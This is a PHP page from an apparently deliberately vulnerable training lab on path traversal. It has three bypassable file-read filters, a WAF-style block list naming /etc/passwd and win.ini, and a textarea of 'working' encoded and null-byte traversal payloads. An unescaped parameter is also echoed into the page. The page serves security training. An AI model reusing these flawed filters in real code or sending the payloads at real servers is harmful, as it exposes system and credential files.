<?php
// DVPS - Path Traversal Bypass Lab
$vuln = $_GET['vuln'] ?? 'basic';
$file = $_GET['file'] ?? 'file1.txt';

// Create sample files
$base_dir = 'protected_files/';
if (!is_dir($base_dir)) {
    mkdir($base_dir, 0755, true);
    file_put_contents($base_dir . 'file1.txt', 'This is file 1');
    file_put_contents($base_dir . 'file2.txt', 'This is file 2');
    file_put_contents($base_dir . 'secret.txt', 'SECRET: DB_PASSWORD=admin123');
}

$content = '';
$error = '';
$filtered_file = $file;

// Security filters
function basic_traversal_filter($input) {
    if (strpos($input, '..') !== false || strpos($input, '/') !== false) {
        return false;
    }
    return $input;
}

function advanced_traversal_filter($input) {
    $filtered = $input;
    // Block common traversal patterns
    $patterns = [
        '/\.\.\//', '/\.\.\\\\/', '/\/\//', '/\\\\/',
        '/%2e%2e%2f/', '/%2e%2e\//', '/\.%2e\//'
    ];

    foreach ($patterns as $pattern) {
        if (preg_match($pattern, $filtered)) {
            return false;
        }
    }

    // Normalize path
    $filtered = str_replace(['../', '..\\'], '', $filtered);
    $filtered = preg_replace('/\/+/', '/', $filtered);

    return $filtered;
}

function waf_traversal_filter($input) {
    $filtered = $input;

    // Comprehensive blocking
    $blocked_patterns = [
        '/\.\./', '/\/\.\.\//', '/\\\.\.\\\/', '/\.\.%2f/', '/%2e%2e%2f/',
        '/\.%2e%2f/', '/\.%2e\/%2f/', '/\.\.%u2215/', '/\.\.%c0%af/',
        '/\/etc\/passwd/', '/\/windows\/win\.ini/', '/\/proc\/self/',
        '/\.\.\\/', '/\\\.\./', '/\.\.%5c/', '/%2e%2e%5c/'
    ];

    foreach ($blocked_patterns as $pattern) {
        if (preg_match($pattern, $filtered)) {
            return 'BLOCKED_BY_WAF';
        }
    }

    // URL decode and check again
    $decoded = urldecode($filtered);
    foreach ($blocked_patterns as $pattern) {
        if (preg_match($pattern, $decoded)) {
            return 'BLOCKED_BY_WAF_DECODED';
        }
    }

    // Check for absolute paths
    if (strpos($filtered, '/') === 0) {
        return 'ABSOLUTE_PATH_BLOCKED';
    }

    return $filtered;
}

switch($vuln) {
    case 'basic':
        $filtered_file = basic_traversal_filter($file);
        if ($filtered_file === false) {
            $error = "❌ Blocked: Path traversal detected!";
        } else {
            $file_path = $base_dir . $filtered_file;
            if (file_exists($file_path)) {
                $content = file_get_contents($file_path);
            } else {
                $error = "File not found!";
            }
        }
        break;

    case 'advanced':
        $filtered_file = advanced_traversal_filter($file);
        if ($filtered_file === false) {
            $error = "❌ Blocked: Advanced traversal detection!";
        } else {
            $file_path = $base_dir . $filtered_file;
            if (file_exists($file_path)) {
                $content = file_get_contents($file_path);
            } else {
                $error = "File not found!";
            }
        }
        break;

    case 'waf':
        $filtered_file = waf_traversal_filter($file);
        if (in_array($filtered_file, ['BLOCKED_BY_WAF', 'BLOCKED_BY_WAF_DECODED', 'ABSOLUTE_PATH_BLOCKED'])) {
            $error = "❌ Blocked: WAF detected traversal attempt!";
        } else {
            $file_path = $base_dir . $filtered_file;
            if (file_exists($file_path)) {
                $content = file_get_contents($file_path);
            } else {
                $error = "File not found!";
            }
        }
        break;
}
?>
<!DOCTYPE html>
<html>
<head>
    <title>Path Traversal Bypass Lab - DVPS</title>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <link rel="stylesheet" href="../../style.css">

</head>
<body>
    <div class="container">
        <h1>🛡️ Path Traversal Bypass Lab</h1>
        <a href="../index.php">← Back to Protected Labs</a>

        <div class="vuln-type">
            <h3>Security Level: <?= ucfirst($vuln) ?> Traversal Protection</h3>

            <div class="bypass-list">
                <h4>Traversal Bypass Techniques:</h4>
                <ul>
                    <li><strong>URL Encoding:</strong> ..%2f..%2fetc%2fpasswd</li>
                    <li><strong>Double Encoding:</strong> ..%252f..%252fetc%2fpasswd</li>
                    <li><strong>Unicode:</strong> ..%c0%af..%c0%afetc/passwd</li>
                    <li><strong>UTF-8 Overlong:</strong> ..%c0%af..%c0%afetc/passwd</li>
                    <li><strong>Backslashes:</strong> ..\..\windows\win.ini</li>
                    <li><strong>Absolute Paths:</strong> /etc/passwd</li>
                    <li><strong>Null Byte:</strong> ../../../etc/passwd%00</li>
                    <li><strong>Path Normalization:</strong> ....//....//etc/passwd</li>
                </ul>
            </div>
        </div>

        <div>
            <a href="?vuln=basic">Basic Filter</a> |
            <a href="?vuln=advanced">Advanced Filter</a> |
            <a href="?vuln=waf">Enterprise WAF</a>
        </div>

        <form method="GET">
            <input type="hidden" name="vuln" value="<?= $vuln ?>">
            File to read: <input type="text" name="file" value="<?= htmlspecialchars($file) ?>" style="width: 100%;">
            <button type="submit">Read File</button>
        </form>

        <div class="vuln-type">
            <strong>Filtered Input:</strong> <?= htmlspecialchars($filtered_file) ?><br>
            <strong>File Path:</strong> <?= htmlspecialchars($base_dir . $filtered_file) ?>
        </div>

        <?php if ($error): ?>
            <div class="error"><?= $error ?></div>
        <?php endif; ?>

        <?php if ($content): ?>
            <div class="result">
                <strong>File Content:</strong><br>
                <pre><?= htmlspecialchars($content) ?></pre>
            </div>
        <?php endif; ?>

        <div class="vuln-type">
            <h4>Working Bypass Payloads:</h4>
            <textarea style="width: 100%; height: 200px; font-family: monospace;">
# Basic Filter Bypass:
....//....//etc/passwd
..\/..\/etc/passwd
%2e%2e%2f%2e%2e%2fetc%2fpasswd

# Advanced Filter Bypass:
..%252f..%252fetc%2fpasswd
%2e%2e%2f%2e%2e%2fetc%2fpasswd
..%c0%af..%c0%afetc/passwd

# WAF Bypass:
..././..././etc/passwd
..//////..//////etc/passwd
/etc/passwd
\..\..\windows\win.ini

# Null Byte Bypass:
../../../etc/passwd%00
..%2f..%2fetc%2fpasswd%00.jpg

# Backslash Bypass:
..\..\windows\win.ini
..%5c..%5cwindows%5cwin.ini

# Mixed Encoding:
..%255c..%255cwindows%255cwin.ini
..%2f..%5c..%2f..%5cwindows%5cwin.ini

# Unicode Bypass:
%E2%80%AEetc/passwd  # Right-to-Left override
            </textarea>
        </div>
    </div>
</body>
</html>
